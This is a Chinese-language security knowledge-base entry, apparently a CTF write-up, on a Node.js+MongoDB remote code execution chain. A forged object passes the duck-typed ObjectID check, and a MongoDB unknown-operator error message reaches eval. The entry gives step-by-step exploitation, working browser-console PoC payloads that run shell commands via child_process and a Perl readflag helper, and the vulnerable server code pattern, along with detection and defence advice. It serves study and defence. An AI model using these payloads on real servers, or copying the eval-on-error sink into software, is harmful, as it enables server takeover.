---
id: web-nodejs-mongodb-objectid-ducktype-operator-error-eval-rce
title: Node.js+MongoDB ObjectID 鸭子类型与报错消息注入：toHexString/id.length 伪造令任意对象进入查询，$gt 后的未知操作符键名带进 err.message 被 eval 执行
type: scenario
domain: web
path: web/nodejs
technique: mongodb-objectid-ducktype-operator-error-message-eval-rce
tags:
- nodejs
- mongodb
- bson
- objectid
- nosql
- operator-injection
- error-message-injection
- eval
- rce
- socketio
- duck-typing
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:08+08:00'
  notes: 已对照原文全文与截图01-04核对：isValid 鸭子类型分支、length:0 绕过、$gt 后未知键进 err.message、eval(err.message.split(":").pop())、socket.emit 回显与 perl IPC::Open2 与 readflag 交互均与原文一致；dedup 判 new（top related 为未知 _bsontype 空查询接管，非同链）；原文未声明受影响版本，未设 affected_versions；未复跑 PoC。
url: /docs/web/nodejs/web-nodejs-mongodb-objectid-ducktype-operator-error-eval-rce/
draft: false
kb_aliases:
- ObjectID.isValid 鸭子类型绕过
- toHexString 属性伪造
- bson ObjectID 类型混淆
- MongoDB 未知操作符报错注入
- err.message eval RCE
- socket.io 客户端参数注入 ObjectId
- MongoDB unknown operator key eval
- 原型属性伪造绕过 ObjectId 校验
---

## 一句话结论

Node.js 服务把客户端消息里的 `id` 原样交给 `new ObjectId(id)` 并放进 MongoDB 查询时，js-bson 1.x 的 `ObjectID.isValid` 是鸭子类型——只看对象是否有 truthy 的 `toHexString`、以及 `id.id.length` 是否为 12，因此 `{toHexString:'aaa', length:0, id:{length:12}}` 这种普通对象能通过校验，且 `new ObjectId(id)` 会因 `id.toHexString` 分支直接 `return id`；把整个对象作为 `_id` 查询值时，首个合法操作符 `$gt` 之后的任意键会被 MongoDB 当未知操作符报错并把键名写进 `err.message`，若服务端对错误消息做 `eval(err.message.split(':').pop())` 之类的执行，写在键名里的 JS 代码就会被执行，形成任意代码执行。

## 原理

- **可控输入直达 ObjectId**：`GameServer.loadPlayer(socket, id)` 用 `findOne({_id: new ObjectId(id)}, callback)` 查玩家；`id` 来自前端 `Client.getPlayerID()`（原本读 `localStorage.playerID`），攻击者改前端函数即可让 socket.io 把任意 JSON 值（包括对象）传给服务端。原文还发现客户端 JS 静态暴露、进而猜测并直接下载 `js/server` 下整站服务端源码做白盒对比，确认了接收点与错误处理逻辑。
- **`ObjectID.isValid` 鸭子类型**：js-bson 1.x 中校验逻辑是
  `if (id.toHexString) { return id.id.length == 12 || (id.id.length == 24 && checkForHexRegExp.test(id.id)); }`
  一个普通对象只要带 truthy 的 `toHexString`（如字符串 `'aaa'`）和 `id: {length:12}` 就能通过，不需要真的是字符串或 Buffer。
- **构造函数 `return id` 分支**：通过校验后，bson 1.x 的 `ObjectID(id)` 依次判断——`id.length === 12` 时把整个 `id` 当 12 字节 id 存进 `this.id`（随后 `ObjectID.toHexString()` 执行 `hexString += hexTable[this.id.charCodeAt(i)]` 时，`{length:12}` 没有 `charCodeAt`，抛 `TypeError: this.id.charCodeAt is not a function`）；否则若 `id.toHexString` 为真，则走 "Duck-typing to support ObjectId from different npm packages" 分支 `return id`，把攻击者原始对象原样返回。原文第一次用 `{toHexString:'aaa', id:{length:12}}` 遇到序列化报错，最终在顶层加 `length: 0`（使其不等于 12、不落入 12 字节分支）得到 `{toHexString:'aaa', length:0, id:{length:12}}`，`new ObjectId(id)` 即返回该对象本身。
- **MongoDB 操作符解析与报错带键名**：返回的对象进入查询文档 `_id: {...}`，MongoDB 把字段值当作操作符表达式解析。原文提示 `db.a.find({"b":{"$gt":1,"c":"d"}})`：内置操作符必须放在最前面（`$gt`），它之后的普通键无法被识别会报错，且报错信息会带上这个键名。
- **错误消息进入 eval**：挑战版 `loadPlayer` 在回调中加了 `if (err) { eval(err.message.split(':').pop()); }`，即取错误消息最后一个冒号之后的部分 `eval`。把键名设为任意 JS 代码（如 `process.chdir('/');socket.emit('aaa');socket.emit(require('child_process').execSync('ls').toString('utf-8'))`），未知操作符报错消息末尾就是这个键名，被 `eval` 后执行。注意 `split(':').pop()` 会被键名里的字面冒号截断，所以需要冒号的串（如 Perl 的 `IPC::Open2`）要在运行期用 `String.fromCharCode(58)` 拼出来。
- **回显通道**：服务进程没有直接回显，`eval` 内的 `socket.emit(...)` 可把命令输出作为事件发回客户端；`execSync` 返回 Buffer，需 `.toString('utf-8')`。远程没有方便的 shell 交互时，原文用 `execSync` 跑 Perl `IPC::Open2` 脚本与 `./readflag` 交互（读算式、eval 得答案写回、取 flag）。

## 触发条件

- 后端为 Node.js + MongoDB，接口/消息处理器把客户端传来的 `id`（或其他字段值）不做 `typeof === 'string'` 校验就传给 `new ObjectId(id)` 或直接作为查询字段值。
- 依赖为 js-bson 1.x（存在 `id.toHexString` 鸭子类型分支；新版本行为可能不同）。
- MongoDB 接受该查询并把字段值按操作符语法解析：对象首键是合法操作符（如 `$gt`/`$ne`），其后的未知操作符键会触发带键名的报错。
- 应用对 `err.message` 等错误字符串存在 `eval`、`Function`、模板求值、日志拼接后二次解析等“执行”型 sink（本挑战为 `eval(err.message.split(':').pop())`）。
- 攻击者能控制前端反应的值（前端 JS 可改、localStorage 参数、自定义 socket 消息等）。

## 利用步骤

1. 看客户端代码找到 `Client.getPlayerID()`/`localStorage.playerID` 等参数来源，并尝试下载静态托管的服务端源码（原文 `js/client` 公开后顺手拉到 `js/server`），确认 `new ObjectId(id)`、MongoDB 查询与 `err` 处理代码。
2. 在浏览器控制台覆盖取值函数为可控对象，例如 `Client.getPlayerID = () => ({toHexString:'aaa', id:{length:12}})`，确认服务端不因入参类型拒绝。
3. 若报 `this.id.charCodeAt is not a function`，说明对象落入了 `id.length === 12` 分支；给顶层对象加 `length: 0`（只要不是 12）让其走 `id.toHexString → return id` 分支。
4. 构造对象：首键放合法操作符 `$gt: 1`，第二个键名放要执行的 JS 字符串（用反引号模板/计算属性键写入），再附上 `toHexString`、`length:0`、`id:{length:12}` 让 `new ObjectId` 原样返回对象。
5. 触发 `loadPlayer`（原文点 “Play”/“Start Game”）：MongoDB 对第二个键报未知操作符错误 → 服务端 `eval(err.message.split(':').pop())` 执行键名中的 JS。
6. 用 `require('child_process').execSync(...)` 执行命令并以 `socket.emit(...)` 回传结果；如需 `:` 字面量（例如 Perl 的 `IPC::Open2`），在代码里用 `String.fromCharCode(58)` 拼接，避免被 `split(':')` 截断。遇到只许交互的 `readflag`，可用 Perl `IPC::Open2` 读写其 stdin/stdout 代为作答后回传输出。

## PoC

```js
// 浏览器控制台：覆盖前端取值函数，经 socket.io 把任意对象发给服务端 loadPlayer
Client.getPlayerID = () => ({
  "$gt": 1,                       // 第一个键必须是 MongoDB 合法操作符
  [`process.chdir('/');socket.emit('aaa');socket.emit(require('child_process').execSync('ls').toString('utf-8'))`]: "bb",
  toHexString: 'aaa',             // truthy，触发 isValid 的鸭子类型分支
  length: 0,                      // 不等于 12，避免落入 12 字节 id 分支
  id: { length: 12 }              // isValid 检查 id.id.length == 12
});
// 触发后：MongoDB 报 unknown operator: <键名>，err.message.split(':').pop() 得到键名 -> eval 执行
```

```js
// 服务端等价的漏洞模式（挑战版代码的逻辑）
GameServer.loadPlayer = function (socket, id) {
  GameServer.server.db.collection('players').findOne({ _id: new ObjectId(id) }, function (err, doc) {
    if (err) {
      eval(err.message.split(':').pop());   // 错误消息最后一段被当作 JS 执行
    }
    // ...
  });
};
```

```js
// 原文最终 payload 的键名形态（节选）：用 String.fromCharCode(58) 拼出 Perl 的 IPC::Open2 的两个冒号
Client.getPlayerID = () => ({
  "$gt": 1,
  [`process.chdir('/');socket.emit('aaa');socket.emit(require('child_process').execSync('perl -e \\'use warnings;use strict;use IPC'+String.fromCharCode(58)+String.fromCharCode(58)+'Open2;$| = 1;chdir("/");my $pid = open2(\\*out2, \\*in2, "./readflag") or die;...\\'').toString('utf-8'))`]: "bb",
  toHexString: 'aaa',
  length: 0,
  id: { length: 12 }
});
```

注：PoC 仅示意原文链路的 payload 结构，未在本机执行。

## 变体与关联

- 变体：`ObjectID.isValid` 的鸭子类型同样可用来让对象“伪装/消失”为查询条件（如未知 `_bsontype` 或 ObjectId 类型混淆导致查询条件被序列化成空文档 `{}`，命中第一个用户完成密码重置）：[[web-nodejs-mongodb-bson-unknown-bsontype-empty-query-takeover]]。
- 变体：不需要 ObjectId 包装时，任何把 JSON 对象直接当查询值的地方都能做 MongoDB 操作符注入，如 `$regex` 前缀盲注：[[web-nodejs-mongodb-json-operator-injection-prefix-oracle]]、[[web-nodejs-strapi-password-reset-nosql-injection]]。
- 变体（sink）：把 `err.message` 交给 `eval`/`new Function`/模板引擎/日志二次解析器的应用，都可把“报错中可控片段”升级为代码执行；报错带键名的数据库/模板/解析器（MongoDB 未知操作符、JSON 解析错误回显键名等）都可做同样的事。
- 变体（截断规避）：若上层用 `split(':').pop()` 之类按冒号切分，payload 中避免字面冒号，用 `String.fromCharCode(58)`、`\x3a` 等在运行期构造。
- 边界：js-bson 新版本修复鸭子类型分派后不成立；MongoDB 版本/驱动对混合操作符键的报错文案可能不含完整键名；服务端不执行错误消息时只剩信息泄露或拒绝服务。

## 检测与防御

- 检测：请求/WebSocket 消息中出现 `toHexString`、`id:{length:...}`、`_bsontype`、`$` 开头的键或把对象传进应为字符串的字段；MongoDB 日志/慢查询出现 unknown operator；服务端代码中出现 `eval(`、`new Function(` 且参数来自 `err.message`/异常字符串；浏览器端被篡改的 `Client.getPlayerID` 等前端函数不易直接检测，但服务端类型异常可作为信号。
- 防御：对 `id` 等字段做严格类型校验（`typeof x === 'string'`，再校验 12 字节/24 位十六进制），拒绝对象和数组；不要把请求体对象直接传给 `new ObjectId()` 或 ORM 查询；用 schema 校验并对查询值显式 `String()` 或 `$eq` 包装。
- 严禁对 `err.message`、异常文本等外部可控字符串做 `eval`/`Function`/模板求值；错误只返回固定文案，详细错误写日志并转义。
- 静态资源目录只托管前端构建产物，不要把 `js/server` 等服务端源码放在可被 Web 直接下载的位置。
